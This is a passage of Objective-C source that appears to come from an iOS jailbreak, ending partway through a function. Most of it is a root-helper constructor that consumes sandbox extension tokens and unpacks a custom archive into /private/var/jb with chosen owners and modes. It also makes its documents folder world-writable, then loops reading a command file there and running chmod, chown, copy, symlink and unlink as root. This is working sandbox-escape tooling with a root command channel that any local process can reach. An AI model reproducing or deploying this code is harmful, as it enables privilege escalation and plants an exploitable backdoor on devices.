#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "krw_util.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/dyld.h>
#import <mach-o/loader.h>
#import <mach/mach.h>
#import <Metal/Metal.h>
#import <UIKit/UIKit.h>
#import <os/log.h>
#import <sys/sysctl.h>
#import <dlfcn.h>
#import <crt_externs.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <pthread.h>
#import <spawn.h>
#import <stdarg.h>
#import <stdint.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/wait.h>
#import <time.h>
#import <unistd.h>

extern char** environ;

static void ProbeHelperAppend(char* report, size_t capacity, size_t* length, const char* format, ...) {
    if (!report || !length || *length >= capacity) return;
    va_list args;
    va_start(args, format);
    int written = vsnprintf(report + *length, capacity - *length, format, args);
    va_end(args);
    if (written < 0) return;
    size_t add = (size_t)written;
    if (add >= capacity - *length) add = capacity - *length - 1;
    *length += add;
}

static int ProbeHelperWriteProbe(const char* path, const char* text) {
    errno = 0;
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return errno ? errno : -1;
    size_t len = strlen(text);
    ssize_t n = write(fd, text, len);
    int result = (n == (ssize_t)len) ? 0 : (errno ? errno : -2);
    close(fd);
    return result;
}

static int ProbeCopySmallFile(const char* source, const char* destination) {
    int in = open(source, O_RDONLY);
    if (in < 0) return -(errno ? errno : -1);
    char buffer[4096];
    ssize_t n = read(in, buffer, sizeof(buffer));
    int readErrno = errno;
    close(in);
    if (n < 0) return -(readErrno ? readErrno : EIO);
    int out = open(destination, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (out < 0) return -(errno ? errno : -1);
    ssize_t w = write(out, buffer, (size_t)n);
    int writeErrno = errno;
    close(out);
    return (w == n) ? 0 : -(writeErrno ? writeErrno : EIO);
}

static void ProbeExecTest(const char* label, const char* exe, char* const argv[], const char* outPath, char* report, size_t reportCapacity, size_t* reportLen) {
    posix_spawn_file_actions_t actions;
    posix_spawn_file_actions_init(&actions);
    posix_spawn_file_actions_addopen(&actions, STDOUT_FILENO, outPath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    posix_spawn_file_actions_adddup2(&actions, STDOUT_FILENO, STDERR_FILENO);
    pid_t child = -1;
    errno = 0;
    int spawnRet = posix_spawn(&child, exe, &actions, NULL, argv, environ);
    int spawnErrno = errno;
    posix_spawn_file_actions_destroy(&actions);
    int waitStatus = -1;
    if (spawnRet == 0) waitpid(child, &waitStatus, 0);
    char first[256] = {0};
    int fd = open(outPath, O_RDONLY);
    if (fd >= 0) {
        ssize_t n = read(fd, first, sizeof(first) - 1);
        close(fd);
        if (n > 0) {
            for (ssize_t i = 0; i < n; ++i) if (first[i] == '\n' || first[i] == '\r') first[i] = ' ';
        }
    }
    ProbeHelperAppend(report, reportCapacity, reportLen, "exec %s: ret=%d errno=%d pid=%d wait=%d out=%s\n", label, spawnRet, spawnErrno, (int)child, waitStatus, first);
}

static int ProbeCopyLargeFile(const char* source, const char* destination, mode_t mode) {
    int in = open(source, O_RDONLY);
    if (in < 0) return -(errno ? errno : -1);
    int out = open(destination, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (out < 0) {
        int err = -(errno ? errno : -1);
        close(in);
        return err;
    }
    uint8_t* buf = (uint8_t*)malloc(64 * 1024);
    if (!buf) { close(in); close(out); return -ENOMEM; }
    int result = 0;
    while (1) {
        ssize_t n = read(in, buf, 64 * 1024);
        if (n < 0) { result = -(errno ? errno : -1); break; }
        if (n == 0) break;
        ssize_t done = 0;
        while (done < n) {
            ssize_t w = write(out, buf + done, (size_t)(n - done));
            if (w <= 0) { result = -(errno ? errno : -1); break; }
            done += w;
        }
        if (result != 0) break;
    }
    free(buf);
    close(in);
    fchmod(out, mode);
    close(out);
    return result;
}

typedef struct __attribute__((packed)) {
    uint8_t type;
    uint8_t reserved[3];
    uint32_t mode;
    uint32_t uid;
    uint32_t gid;
    uint32_t pathLen;
    uint64_t dataLen;
} ProbeRcpkgHeader;

static int ProbeReadFull(int fd, void* buffer, size_t length) {
    uint8_t* p = (uint8_t*)buffer;
    size_t done = 0;
    while (done < length) {
        ssize_t n = read(fd, p + done, length - done);
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static int ProbeWriteFull(int fd, const void* buffer, size_t length) {
    const uint8_t* p = (const uint8_t*)buffer;
    size_t done = 0;
    while (done < length) {
        ssize_t n = write(fd, p + done, length - done);
        if (n <= 0) return -1;
        done += (size_t)n;
    }
    return 0;
}

static void ProbeSkipBytes(int fd, uint64_t length) {
    uint8_t scratch[512];
    uint64_t remaining = length;
    while (remaining > 0) {
        size_t chunk = (remaining > sizeof(scratch)) ? sizeof(scratch) : (size_t)remaining;
        if (ProbeReadFull(fd, scratch, chunk) != 0) return;
        remaining -= chunk;
    }
}

static void ProbeUnpackRcpkg(const char* archivePath, char* report, size_t reportCapacity, size_t* reportLen) {
    int fd = open(archivePath, O_RDONLY);
    if (fd < 0) {
        ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: open_errno=%d\n", errno);
        return;
    }
    char magic[8] = {0};
    if (ProbeReadFull(fd, magic, sizeof(magic)) != 0 || memcmp(magic, "RCPKG001", 8) != 0) {
        ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: bad_magic\n");
        close(fd);
        return;
    }
    char pathBuf[4096];
    char dest[4300];
    uint8_t* copyBuf = (uint8_t*)malloc(64 * 1024);
    int dirs = 0, files = 0, links = 0, errors = 0, chownErrors = 0;
    int lastError = 0;
    while (copyBuf) {
        ProbeRcpkgHeader h;
        if (ProbeReadFull(fd, &h, sizeof(h)) != 0) {
            errors++;
            lastError = EIO;
            break;
        }
        if (h.type == 0) break;
        if (h.pathLen == 0 || h.pathLen >= sizeof(pathBuf)) {
            errors++;
            lastError = EINVAL;
            break;
        }
        if (ProbeReadFull(fd, pathBuf, h.pathLen) != 0) {
            errors++;
            lastError = EIO;
            break;
        }
        pathBuf[h.pathLen] = '\0';
        snprintf(dest, sizeof(dest), "/private/var/jb/%s", pathBuf);
        if (h.type == 1) {
            errno = 0;
            int rc = mkdir(dest, h.mode & 0777);
            if (rc != 0 && errno != EEXIST) {
                errors++;
                lastError = errno;
            } else {
                dirs++;
            }
            chmod(dest, h.mode & 07777);
            if (chown(dest, (uid_t)h.uid, (gid_t)h.gid) != 0) chownErrors++;
            ProbeSkipBytes(fd, h.dataLen);
        } else if (h.type == 2) {
            errno = 0;
            int out = open(dest, O_WRONLY | O_CREAT | O_TRUNC, 0600);
            if (out < 0) {
                errors++;
                lastError = errno;
                ProbeSkipBytes(fd, h.dataLen);
                continue;
            }
            uint64_t remaining = h.dataLen;
            int writeOk = 1;
            while (remaining > 0) {
                size_t chunk = (remaining > (64 * 1024)) ? (64 * 1024) : (size_t)remaining;
                if (ProbeReadFull(fd, copyBuf, chunk) != 0) {
                    writeOk = 0;
                    lastError = EIO;
                    break;
                }
                if (ProbeWriteFull(out, copyBuf, chunk) != 0) {
                    writeOk = 0;
                    lastError = errno ? errno : EIO;
                }
                remaining -= chunk;
            }
            if (!writeOk) errors++;
            else files++;
            fchmod(out, h.mode & 07777);
            if (fchown(out, (uid_t)h.uid, (gid_t)h.gid) != 0) chownErrors++;
            close(out);
        } else if (h.type == 3) {
            if (h.dataLen > 4095) {
                errors++;
                lastError = ENAMETOOLONG;
                ProbeSkipBytes(fd, h.dataLen);
                continue;
            }
            if (ProbeReadFull(fd, pathBuf, (size_t)h.dataLen) != 0) {
                errors++;
                lastError = EIO;
                break;
            }
            pathBuf[h.dataLen] = '\0';
            errno = 0;
            if (unlink(dest) != 0 && errno == EISDIR) rmdir(dest);
            errno = 0;
            if (symlink(pathBuf, dest) != 0) {
                errors++;
                lastError = errno;
            } else {
                links++;
            }
            lchown(dest, (uid_t)h.uid, (gid_t)h.gid);
        } else {
            errors++;
            lastError = EINVAL;
            break;
        }
    }
    if (copyBuf) free(copyBuf);
    close(fd);
    ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: dirs=%d files=%d links=%d errors=%d chown_errors=%d last_errno=%d\n",
                      dirs, files, links, errors, chownErrors, lastError);
    struct stat st;
    if (stat("/private/var/jb/usr/bin/dpkg", &st) == 0) {
        ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: dpkg size=%lld mode=%o\n", (long long)st.st_size, st.st_mode & 07777);
    } else {
        ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: dpkg stat_errno=%d\n", errno);
    }
    char linkTarget[256] = {0};
    ssize_t linkLen = readlink("/private/var/jb/var/mobile", linkTarget, sizeof(linkTarget) - 1);
    if (linkLen > 0) {
        linkTarget[linkLen] = '\0';
        ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: var/mobile -> %s\n", linkTarget);
    } else {
        ProbeHelperAppend(report, reportCapacity, reportLen, "rcpkg: var/mobile readlink_errno=%d\n", errno);
    }
}

static void ProbeHelperAppendFile(const char* path, const char* text) {
    if (!path || !text) return;
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    size_t len = strlen(text);
    size_t done = 0;
    while (done < len) {
        ssize_t w = write(fd, text + done, len - done);
        if (w <= 0) break;
        done += (size_t)w;
    }
    close(fd);
}

static ssize_t ProbeHelperReadSmallFile(const char* path, char* out, size_t cap) {
    if (!path || !out || cap == 0) return -1;
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, out, cap);
    close(fd);
    if (n >= 0) {
        if ((size_t)n < cap) out[n] = '\0';
        else out[cap - 1] = '\0';
    }
    return n;
}

typedef struct {
    char exe[128];
    char name[200];
    char bundle[200];
} ProbeBridgeAppInfo;

static int ProbeBridgeCollectApps(ProbeBridgeAppInfo* apps, int maxApps) {
    int count = 0;
    DIR* top = opendir("/var/containers/Bundle/Application");
    if (!top) return 0;
    struct dirent* e;
    while ((e = readdir(top)) != NULL && count < maxApps) {
        if (e->d_name[0] == '.') continue;
        char containerPath[1400];
        snprintf(containerPath, sizeof(containerPath), "/var/containers/Bundle/Application/%s", e->d_name);
        DIR* inner = opendir(containerPath);
        if (!inner) continue;
        struct dirent* ae;
        while ((ae = readdir(inner)) != NULL && count < maxApps) {
            size_t nlen = strlen(ae->d_name);
            if (nlen < 5 || strcmp(ae->d_name + nlen - 4, ".app") != 0) continue;
            char infoPath[1800];
            snprintf(infoPath, sizeof(infoPath), "%s/%s/Info.plist", containerPath, ae->d_name);
            @autoreleasepool {
                NSDictionary* info = [NSDictionary dictionaryWithContentsOfFile:[NSString stringWithUTF8String:infoPath]];
                if (![info isKindOfClass:[NSDictionary class]]) continue;
                id bundleValue = info[@"CFBundleIdentifier"];
                id nameValue = info[@"CFBundleDisplayName"];
                if (![nameValue isKindOfClass:[NSString class]]) nameValue = info[@"CFBundleName"];
                id exeValue = info[@"CFBundleExecutable"];
                NSString* bundle = [bundleValue isKindOfClass:[NSString class]] ? bundleValue : @"?";
                NSString* name = [nameValue isKindOfClass:[NSString class]] ? nameValue : [NSString stringWithUTF8String:ae->d_name];
                NSString* exe = [exeValue isKindOfClass:[NSString class]] ? exeValue : @"";
                ProbeBridgeAppInfo* a = &apps[count++];
                strlcpy(a->exe, exe.UTF8String ?: "", sizeof(a->exe));
                strlcpy(a->name, name.UTF8String ?: "", sizeof(a->name));
                strlcpy(a->bundle, bundle.UTF8String ?: "", sizeof(a->bundle));
            }
        }
        closedir(inner);
    }
    closedir(top);
    return count;
}

static void ProbeBridgeListApps(char* out, size_t cap, size_t* len) {
    ProbeBridgeAppInfo* apps = (ProbeBridgeAppInfo*)calloc(256, sizeof(ProbeBridgeAppInfo));
    if (!apps) { ProbeHelperAppend(out, cap, len, "ERR out of memory\n"); return; }
    int n = ProbeBridgeCollectApps(apps, 256);
    ProbeHelperAppend(out, cap, len, "OK\nInstalled apps (%d):\n", n);
    for (int i = 0; i < n; ++i) {
        ProbeHelperAppend(out, cap, len, "%s | %s | %s\n", apps[i].name, apps[i].bundle, apps[i].exe);
    }
    free(apps);
}

static void ProbeBridgeListProcs(char* out, size_t cap, size_t* len) {
    ProbeBridgeAppInfo* apps = (ProbeBridgeAppInfo*)calloc(256, sizeof(ProbeBridgeAppInfo));
    int appCount = apps ? ProbeBridgeCollectApps(apps, 256) : 0;
    int mib[4] = {CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0};
    size_t size = 0;
    if (sysctl(mib, 4, NULL, &size, NULL, 0) != 0 || size == 0) {
        ProbeHelperAppend(out, cap, len, "ERR sysctl size errno=%d\n", errno);
        free(apps);
        return;
    }
    void* buf = malloc(size);
    if (!buf) { ProbeHelperAppend(out, cap, len, "ERR out of memory\n"); free(apps); return; }
    if (sysctl(mib, 4, buf, &size, NULL, 0) != 0) {
        ProbeHelperAppend(out, cap, len, "ERR sysctl read errno=%d\n", errno);
        free(buf); free(apps);
        return;
    }
    size_t count = size / sizeof(struct kinfo_proc);
    struct kinfo_proc* procs = (struct kinfo_proc*)buf;
    ProbeHelperAppend(out, cap, len, "OK\nRunning processes (%zu):\n", count);
    for (size_t i = 0; i < count; ++i) {
        int pid = procs[i].kp_proc.p_pid;
        char comm[32] = {0};
        strlcpy(comm, procs[i].kp_proc.p_comm, sizeof(comm));
        const char* matchedName = NULL;
        const char* matchedBundle = NULL;
        for (int a = 0; a < appCount; ++a) {
            if (apps[a].exe[0] && strcmp(apps[a].exe, comm) == 0) {
                matchedName = apps[a].name;
                matchedBundle = apps[a].bundle;
                break;
            }
        }
        if (matchedBundle) ProbeHelperAppend(out, cap, len, "%d %s | %s | %s\n", pid, comm, matchedName, matchedBundle);
        else ProbeHelperAppend(out, cap, len, "%d %s\n", pid, comm);
    }
    free(buf);
    free(apps);
}

static void ProbeGpuChildLog(const char* path, const char* text) {
    os_log(OS_LOG_DEFAULT, "%{public}s", text);
    if (path && *path) {
        int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0666);
        if (fd >= 0) { write(fd, text, strlen(text)); close(fd); }
    }
    int fd = open("/tmp/gpu-child.log", O_WRONLY | O_CREAT | O_APPEND, 0666);
    if (fd >= 0) { write(fd, text, strlen(text)); close(fd); }
}

__attribute__((constructor)) static void ProbeGpuChildConstructor(void) {
    int argc = *_NSGetArgc();
    char** argv = *_NSGetArgv();
    if (argc < 2 || !argv || !argv[1] || strcmp(argv[1], "--gpu-child") != 0) return;
    const char* logPath = (argc >= 3 && argv[2]) ? argv[2] : NULL;
    char line[512] = {0};
    snprintf(line, sizeof(line), "GPUCHILD start pid=%d uid=%d argc=%d path=%s\n", getpid(), getuid(), argc, logPath ? logPath : "(none)");
    ProbeGpuChildLog(logPath, line);
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        snprintf(line, sizeof(line), "GPUCHILD device=%s\n", dev ? dev.name.UTF8String : "nil");
        ProbeGpuChildLog(logPath, line);
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        id<MTLBuffer> src = dev ? [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared] : nil;
        id<MTLBuffer> dst = dev ? [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared] : nil;
        if (src.contents) memset(src.contents, 0x5a, 0x4000);
        if (q && src && dst) {
            id<MTLCommandBuffer> cb = [q commandBuffer];
            id<MTLBlitCommandEncoder> enc = [cb blitCommandEncoder];
            [enc copyFromBuffer:src sourceOffset:0 toBuffer:dst destinationOffset:0 size:0x4000];
            [enc endEncoding];
            [cb commit];
            [cb waitUntilCompleted];
            snprintf(line, sizeof(line), "GPUCHILD blit status=%ld first=%02x\n", (long)cb.status, dst.contents ? ((const uint8_t*)dst.contents)[0] : 0);
            ProbeGpuChildLog(logPath, line);
        } else {
            ProbeGpuChildLog(logPath, "GPUCHILD metal setup failed\n");
        }
        long sleepMs = (argc >= 4 && argv[3]) ? strtol(argv[3], NULL, 10) : 1500;
        if (sleepMs < 0) sleepMs = 0;
        if (sleepMs > 60000) sleepMs = 60000;
        snprintf(line, sizeof(line), "GPUCHILD sleeping %ld ms\n", sleepMs);
        ProbeGpuChildLog(logPath, line);
        usleep((useconds_t)sleepMs * 1000);
    }
    snprintf(line, sizeof(line), "GPUCHILD exit pid=%d\n", getpid());
    ProbeGpuChildLog(logPath, line);
    _exit(0);
}

__attribute__((constructor)) static void ProbeRootHelperConstructor(void) {
    int argc = *_NSGetArgc();
    char** argv = *_NSGetArgv();
    if (argc < 2 || !argv || !argv[1] || strcmp(argv[1], "--root-helper") != 0) return;
    const char* outputPath = (argc >= 3 && argv[2]) ? argv[2] : "/tmp/root_helper_status.txt";
    char status[512] = {0};
    snprintf(status, sizeof(status), "ROOT_HELPER_OK uid=%d euid=%d gid=%d pid=%d argc=%d\n", getuid(), geteuid(), getgid(), getpid(), argc);
    os_log(OS_LOG_DEFAULT, "ROOT_HELPER_CONSTRUCTOR uid=%{public}d euid=%{public}d gid=%{public}d pid=%{public}d argc=%{public}d", getuid(), geteuid(), getgid(), getpid(), argc);
    int fd = open(outputPath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) { write(fd, status, strlen(status)); close(fd); }

    char docsDir[1024] = {0};
    strlcpy(docsDir, outputPath, sizeof(docsDir));
    char* lastSlash = strrchr(docsDir, '/');
    if (lastSlash) *lastSlash = '\0';
    chmod(docsDir, 0777);
    {
        static const char* const worldFiles[] = {
            "sbx-hold.txt", "spawn-profile.txt", "sileo-container.txt",
            "tok_root_all_rw", "tok_jb_rw", "tok_root_rw", "tok_tmp_rw", "tok_mobile_rw", "tok_jb_exec"
        };
        for (size_t wi = 0; wi < sizeof(worldFiles) / sizeof(worldFiles[0]); ++wi) {
            char worldPath[1200] = {0};
            snprintf(worldPath, sizeof(worldPath), "%s/%s", docsDir, worldFiles[wi]);
            chmod(worldPath, 0666);
        }
    }

    static const char* const tokenNames[] = {
        "tok_root_all_rw", "tok_jb_rw", "tok_root_rw", "tok_tmp_rw", "tok_mobile_rw", "tok_jb_exec"
    };
    int64_t (*consumeFn)(const char*) = (int64_t (*)(const char*))(uintptr_t)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    char report[8192] = {0};
    size_t reportLen = 0;
    ProbeHelperAppend(report, sizeof(report), &reportLen, "ROOT_HELPER_OK uid=%d euid=%d gid=%d pid=%d argc=%d\nconsume_fn=%d docs=%s\n",
                      getuid(), geteuid(), getgid(), getpid(), argc, consumeFn != NULL, docsDir);
    for (size_t i = 0; i < sizeof(tokenNames) / sizeof(tokenNames[0]); ++i) {
        char tokenPath[1200] = {0};
        snprintf(tokenPath, sizeof(tokenPath), "%s/%s", docsDir, tokenNames[i]);
        errno = 0;
        int tfd = open(tokenPath, O_RDONLY);
        if (tfd < 0) {
            ProbeHelperAppend(report, sizeof(report), &reportLen, "token %s: open_errno=%d\n", tokenNames[i], errno);
            continue;
        }
        char token[4096] = {0};
        ssize_t n = read(tfd, token, sizeof(token) - 1);
        int readErrno = errno;
        close(tfd);
        if (n <= 0) {
            ProbeHelperAppend(report, sizeof(report), &reportLen, "token %s: read_ret=%zd errno=%d\n", tokenNames[i], n, readErrno);
            continue;
        }
        token[n] = '\0';
        int64_t handle = -1;
        int consumeErrno = 0;
        if (consumeFn) {
            errno = 0;
            handle = consumeFn(token);
            consumeErrno = errno;
        }
        ProbeHelperAppend(report, sizeof(report), &reportLen, "token %s: len=%zd handle=%lld errno=%d\n",
                          tokenNames[i], n, (long long)handle, consumeErrno);
    }

    char sileoContainer[1024] = {0};
    char sileoContainerFile[1200] = {0};
    snprintf(sileoContainerFile, sizeof(sileoContainerFile), "%s/sileo-container.txt", docsDir);
    int sileoContainerFd = open(sileoContainerFile, O_RDONLY);
    if (sileoContainerFd >= 0) {
        ssize_t containerLen = read(sileoContainerFd, sileoContainer, sizeof(sileoContainer) - 1);
        close(sileoContainerFd);
        if (containerLen > 0) {
            sileoContainer[containerLen] = '\0';
            while (containerLen > 0 && (sileoContainer[containerLen - 1] == '\n' || sileoContainer[containerLen - 1] == '\r' ||
                                        sileoContainer[containerLen - 1] == ' ' || sileoContainer[containerLen - 1] == '\t')) {
                sileoContainer[--containerLen] = '\0';
            }
            int copied = 0, copyErrors = 0;
            for (size_t i = 0; i < sizeof(tokenNames) / sizeof(tokenNames[0]); ++i) {
                char src[1200] = {0}, dst[1600] = {0};
                snprintf(src, sizeof(src), "%s/%s", docsDir, tokenNames[i]);
                snprintf(dst, sizeof(dst), "%s/Documents/%s", sileoContainer, tokenNames[i]);
                if (ProbeCopySmallFile(src, dst) == 0) copied++; else copyErrors++;
            }
            ProbeHelperAppend(report, sizeof(report), &reportLen, "sileo_tokens: container=%s copied=%d errors=%d\n", sileoContainer, copied, copyErrors);
        } else {
            ProbeHelperAppend(report, sizeof(report), &reportLen, "sileo_tokens: empty_container_file\n");
        }
    } else {
        ProbeHelperAppend(report, sizeof(report), &reportLen, "sileo_tokens: no_container_file errno=%d\n", errno);
    }

    char selfPath[1024] = {0};
    uint32_t selfPathSize = sizeof(selfPath);
    if (_NSGetExecutablePath(selfPath, &selfPathSize) == 0) {
        char* selfSlash = strrchr(selfPath, '/');
        if (selfSlash) {
            *selfSlash = '\0';
            static const char* const copyTools[] = { "dash", "dpkg", "apt-get" };
            for (size_t ti = 0; ti < sizeof(copyTools) / sizeof(copyTools[0]); ++ti) {
                char srcPath[256] = {0}, dstPath[1300] = {0};
                snprintf(srcPath, sizeof(srcPath), "/var/jb/usr/bin/%s", copyTools[ti]);
                snprintf(dstPath, sizeof(dstPath), "%s/%s", selfPath, copyTools[ti]);
                int copyRc = ProbeCopyLargeFile(srcPath, dstPath, 0755);
                ProbeHelperAppend(report, sizeof(report), &reportLen, "toolcopy %s rc=%d dest=%s\n", copyTools[ti], copyRc, dstPath);
            }
            char prePath[1300] = {0};
            snprintf(prePath, sizeof(prePath), "%s/dash-pre", selfPath);
            struct stat preStat;
            if (stat(prePath, &preStat) == 0) {
                int chmodRc = chmod(prePath, 0755);
                ProbeHelperAppend(report, sizeof(report), &reportLen, "toolpre dash-pre mode=%o size=%lld chmod_rc=%d errno=%d\n",
                                  preStat.st_mode & 07777, (long long)preStat.st_size, chmodRc, errno);
            } else {
                ProbeHelperAppend(report, sizeof(report), &reportLen, "toolpre dash-pre stat_errno=%d\n", errno);
            }
        }
    }

    char stagePath[1200] = {0};
    snprintf(stagePath, sizeof(stagePath), "%s/stage.rcpkg", docsDir);
    ProbeUnpackRcpkg(stagePath, report, sizeof(report), &reportLen);

    errno = 0;
    int mkrc = mkdir("/private/var/jb", 0755);
    int mkerr = errno;
    ProbeHelperAppend(report, sizeof(report), &reportLen, "mkdir /private/var/jb rc=%d errno=%d\n", mkrc, mkerr);
    int r;
    r = ProbeHelperWriteProbe("/private/var/jb/.rc_probe", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /private/var/jb/.rc_probe rc=%d\n", r); if (r == 0) unlink("/private/var/jb/.rc_probe");
    r = ProbeHelperWriteProbe("/private/var/root/root_helper_proof.txt", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /private/var/root/root_helper_proof.txt rc=%d\n", r);
    r = ProbeHelperWriteProbe("/private/var/root/.rc_probe", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /private/var/root/.rc_probe rc=%d\n", r); if (r == 0) unlink("/private/var/root/.rc_probe");
    r = ProbeHelperWriteProbe("/tmp/root_helper_proof.txt", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /tmp/root_helper_proof.txt rc=%d\n", r);
    r = ProbeHelperWriteProbe("/tmp/.rc_probe", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /tmp/.rc_probe rc=%d\n", r); if (r == 0) unlink("/tmp/.rc_probe");
    r = ProbeHelperWriteProbe("/private/var/mobile/.rc_probe", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /private/var/mobile/.rc_probe rc=%d\n", r); if (r == 0) unlink("/private/var/mobile/.rc_probe");
    r = ProbeHelperWriteProbe("/private/var/mobile/Library/.rc_probe", status); ProbeHelperAppend(report, sizeof(report), &reportLen, "write /private/var/mobile/Library/.rc_probe rc=%d\n", r); if (r == 0) unlink("/private/var/mobile/Library/.rc_probe");

    char execOut[1200] = {0};
    snprintf(execOut, sizeof(execOut), "%s/exec_id.txt", docsDir);
    char* const idArgv[] = { "/usr/bin/id", NULL };
    ProbeExecTest("id", "/usr/bin/id", idArgv, execOut, report, sizeof(report), &reportLen);
    snprintf(execOut, sizeof(execOut), "%s/exec_dpkg.txt", docsDir);
    char* const dpkgArgv[] = { "/var/jb/usr/bin/dpkg", "--version", NULL };
    ProbeExecTest("dpkg", "/var/jb/usr/bin/dpkg", dpkgArgv, execOut, report, sizeof(report), &reportLen);
    snprintf(execOut, sizeof(execOut), "%s/exec_aptget.txt", docsDir);
    char* const aptArgv[] = { "/var/jb/usr/bin/apt-get", "--version", NULL };
    ProbeExecTest("apt-get", "/var/jb/usr/bin/apt-get", aptArgv, execOut, report, sizeof(report), &reportLen);

    ProbeHelperAppend(report, sizeof(report), &reportLen, "ROOT_HELPER_DONE uid=%d\n", getuid());
    os_log(OS_LOG_DEFAULT, "ROOT_HELPER_REPORT %{public}s", report);
    int outfd = open(outputPath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (outfd >= 0) { write(outfd, report, reportLen); close(outfd); }

    char holdFlagPath[1200] = {0};
    snprintf(holdFlagPath, sizeof(holdFlagPath), "%s/sbx-hold.txt", docsDir);
    if (access(holdFlagPath, F_OK) == 0) {
        os_log(OS_LOG_DEFAULT, "ROOT_HELPER_HOLDING pid=%d docs=%{public}s", getpid(), docsDir);
        char resultPath[1200] = {0};
        snprintf(resultPath, sizeof(resultPath), "%s/helper-exec-result.txt", docsDir);
        for (int iter = 0; iter < 36000; ++iter) {
            char stopPath[1200] = {0};
            snprintf(stopPath, sizeof(stopPath), "%s/sbx-stop.txt", docsDir);
            if (access(stopPath, F_OK) == 0) {
                ProbeHelperAppendFile(resultPath, "HOLD_STOP\n");
                break;
            }
            char rootCmdPath[1200] = {0};
            snprintf(rootCmdPath, sizeof(rootCmdPath), "%s/sbx-root-cmd.txt", docsDir);
            if (access(rootCmdPath, F_OK) == 0) {
                char cmdBuf[65536] = {0};
                ssize_t cmdLen = ProbeHelperReadSmallFile(rootCmdPath, cmdBuf, sizeof(cmdBuf) - 1);
                unlink(rootCmdPath);
                if (cmdLen > 0) {
                    ProbeHelperAppendFile(resultPath, "--- ROOTCMD ---\n");
                    char* lineSave = NULL;
                    for (char* rawLine = strtok_r(cmdBuf, "\r\n", &lineSave); rawLine; rawLine = strtok_r(NULL, "\r\n", &lineSave)) {
                        char* line = rawLine;
                        while (*line == ' ' || *line == '\t') line++;
                        if (!*line || *line == '#') continue;
                        char work[2048] = {0};
                        strlcpy(work, line, sizeof(work));
                        char* tokSave = NULL;
                        char* cmd = strtok_r(work, " \t", &tokSave);
                        char* a1 = strtok_r(NULL, " \t", &tokSave);
                        char* a2 = strtok_r(NULL, " \t", &tokSave);
                        char* a3 = strtok_r(NULL, " \t", &tokSave);
                        if (!cmd) continue;
                        if (strcmp(cmd, "RCPKG") == 0 && a1) {
                            char archive[2300] = {0};
                            if (a1[0] == '/') strlcpy(archive, a1, sizeof(archive));
                            else snprintf(archive, sizeof(archive), "%s/%s", docsDir, a1);
                            char subReport[8192] = {0};
                            size_t subLen = 0;
                            ProbeUnpackRcpkg(archive, subReport, sizeof(subReport), &subLen);
                            ProbeHelperAppendFile(resultPath, subReport);
                        } else if (strcmp(cmd, "CHMOD") == 0 && a1 && a2) {
                            errno = 0;
                            int rc = chmod(a2, (mode_t)strtol(a1, NULL, 8));
                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "CHMOD %s %s rc=%d errno=%d\n", a1, a2, rc, errno);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else if (strcmp(cmd, "CHOWN") == 0 && a1 && a2 && a3) {
                            errno = 0;
                            int rc = chown(a3, (uid_t)strtol(a1, NULL, 10), (gid_t)strtol(a2, NULL, 10));
                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "CHOWN %s:%s %s rc=%d errno=%d\n", a1, a2, a3, rc, errno);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else if (strcmp(cmd, "MKDIR") == 0 && a1 && a2) {
                            mode_t mode = (mode_t)strtol(a1, NULL, 8);
                            errno = 0;
                            int rc = mkdir(a2, mode);
                            int mkErr = errno;
                            if (rc == 0) chmod(a2, mode);
                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "MKDIR %s %s rc=%d errno=%d\n", a1, a2, rc, mkErr);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else if (strcmp(cmd, "COPY") == 0 && a1 && a2) {
                            mode_t mode = a3 ? (mode_t)strtol(a3, NULL, 8) : 0755;
                            errno = 0;
                            int rc = ProbeCopyLargeFile(a1, a2, mode);
                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "COPY %s %s mode=%o rc=%d errno=%d\n", a1, a2, mode, rc, errno);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else if (strcmp(cmd, "SYMLINK") == 0 && a1 && a2) {
                            errno = 0;
                            unlink(a2);
                            int rc = symlink(a1, a2);
                            char msg[2300] = {0};
                            snprintf(msg, sizeof(msg), "SYMLINK %s -> %s rc=%d errno=%d\n", a2, a1, rc, errno);
                            ProbeHelperAppendFile(resultPath, msg);
                        } else if (strcmp(cmd, "UNLINK") == 0 && a1) {
                            errno = 0;
                            int rc = unlink(a1);
                            if (rc != 0) rc = rmdir(a1);
